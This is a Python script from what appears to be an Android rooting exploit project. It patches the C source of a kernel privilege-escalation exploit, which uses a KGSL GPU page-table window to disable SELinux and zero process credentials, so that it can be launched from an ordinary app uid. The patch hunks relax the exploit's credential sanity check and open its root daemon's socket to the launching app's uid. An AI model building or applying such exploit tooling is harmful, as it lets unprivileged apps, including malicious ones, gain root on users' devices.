#!/usr/bin/env python3
"""Build the app-capable variant of the juniper temp-root v4 exploit source.

The stock v4 binary (root/exploit/juniper_root_v4) is launchable only from a
uid-0 or uid-2000 (adb shell) launcher: two uid gates reject an Android app
uid (untrusted_app, u0_aNNN):

  * patch_cred_via_pte_window() sanity-checks the cred uid it is about to
    zero (only 2000 or 0 accepted)  -> "cred layout sanity failed"
  * serve_connection() denies any peer uid other than 0/2000 -> 'D'

and the in-exploit daemon self-check ("su --ping" from the same uid that
started the exploit) rides on the same socket gate.

This script makes the two gates accept the launcher uid as well:

  * a file-scope `launcher_uid` (set once at main() entry from getuid(),
    inherited across every fork, so the daemon and standby know it),
  * cred sanity accepts uid == 0 || uid == 2000 || uid == launcher_uid,
  * serve_connection accepts peer.uid == 0 || 2000 || launcher_uid.

Everything else (SELinux-off via the GPU PTE window, cred patch, daemon,
standby, protocol) is untouched.  Behaviour under adb shell / root launchers
is byte-for-byte the same: launcher_uid is then 2000 / 0.
"""
import difflib
import pathlib
import sys

HERE = pathlib.Path(__file__).resolve().parent
ROOT = HERE.parents[1]                       # .../vsmart
DEFAULT_SRC = ROOT / "exploit" / "vsmart_kgsl_root_v4.c"
DEFAULT_DST = HERE.parent / "exploit" / "vsmart_kgsl_root_v4_app.c"
DEFAULT_PATCH = HERE / "vsmart_kgsl_root_v4_app.patch"

EDITS = [
    (
        "static int root_listener = -1;\n"
        "static int root_log_fd = -1;\n"
        "static int root_null_fd = -1;\n",
        "static int root_listener = -1;\n"
        "static int root_log_fd = -1;\n"
        "static int root_null_fd = -1;\n"
        "/* v4-app (auto_reroot): uid of the process that started the exploit.\n"
        " * Launched from an Android app (untrusted_app, uid u0_aNNN) this is the\n"
        " * uid the daemon additionally accepts on its socket (besides 0/2000) and\n"
        " * the pre-patch uid the cred sanity check expects.  Set once in main()\n"
        " * before any fork, so the daemon and its standby inherit it. */\n"
        "static uint32_t launcher_uid = 2000;\n",
    ),
    (
        "    setvbuf(stdout, NULL, _IONBF, 0);\n"
        "    setvbuf(stderr, NULL, _IONBF, 0);\n"
        "\n"
        "    if (argc > 1 && strcmp(argv[1], \"su\") == 0)\n",
        "    setvbuf(stdout, NULL, _IONBF, 0);\n"
        "    setvbuf(stderr, NULL, _IONBF, 0);\n"
        "    launcher_uid = (uint32_t)getuid();\n"
        "\n"
        "    if (argc > 1 && strcmp(argv[1], \"su\") == 0)\n",
    ),
    (
        "    if (usage == 0 || usage > 0x100000ULL || (uid != 2000 && uid != 0) ||\n"
        "        (q[11] >> 48) != 0xffff || (q[17] >> 48) != 0xffff) {\n",
        "    if (usage == 0 || usage > 0x100000ULL ||\n"
        "        (uid != 0 && uid != 2000 && uid != launcher_uid) ||\n"
        "        (q[11] >> 48) != 0xffff || (q[17] >> 48) != 0xffff) {\n",
    ),
    (
        "    if (getsockopt(conn, SOL_SOCKET, SO_PEERCRED, &peer, &peer_length) != 0 ||\n"
        "        peer_length != sizeof(peer) || (peer.uid != 0 && peer.uid != 2000)) {\n",
        "    if (getsockopt(conn, SOL_SOCKET, SO_PEERCRED, &peer, &peer_length) != 0 ||\n"
        "        peer_length != sizeof(peer) ||\n"
        "        (peer.uid != 0 && peer.uid != 2000 && peer.uid != launcher_uid)) {\n",
    ),
]


def main() -> int:
    src = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else DEFAULT_SRC
    dst = pathlib.Path(sys.argv[2]) if len(sys.argv) > 2 else DEFAULT_DST
    patch_out = pathlib.Path(sys.argv[3]) if len(sys.argv) > 3 else DEFAULT_PATCH

    text = src.read_bytes().decode("utf-8")
    out = text
    for old, new in EDITS:
        n = out.count(old)
        if n != 1:
            print(f"ERROR: hunk matched {n} times (expected 1):\n{old!r}", file=sys.stderr)
            return 1
        out = out.replace(old, new, 1)

    dst.parent.mkdir(parents=True, exist_ok=True)
    dst.write_bytes(out.encode("utf-8"))

    diff = difflib.unified_diff(
        text.splitlines(keepends=True),
        out.splitlines(keepends=True),
        fromfile="a/root/exploit/vsmart_kgsl_root_v4.c",
        tofile="b/root/auto_reroot/exploit/vsmart_kgsl_root_v4_app.c",
        n=3,
    )
    patch_out.write_bytes("".join(diff).encode("utf-8"))

    print(f"wrote {dst} ({len(out)} bytes, 4 hunks applied)")
    print(f"wrote {patch_out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
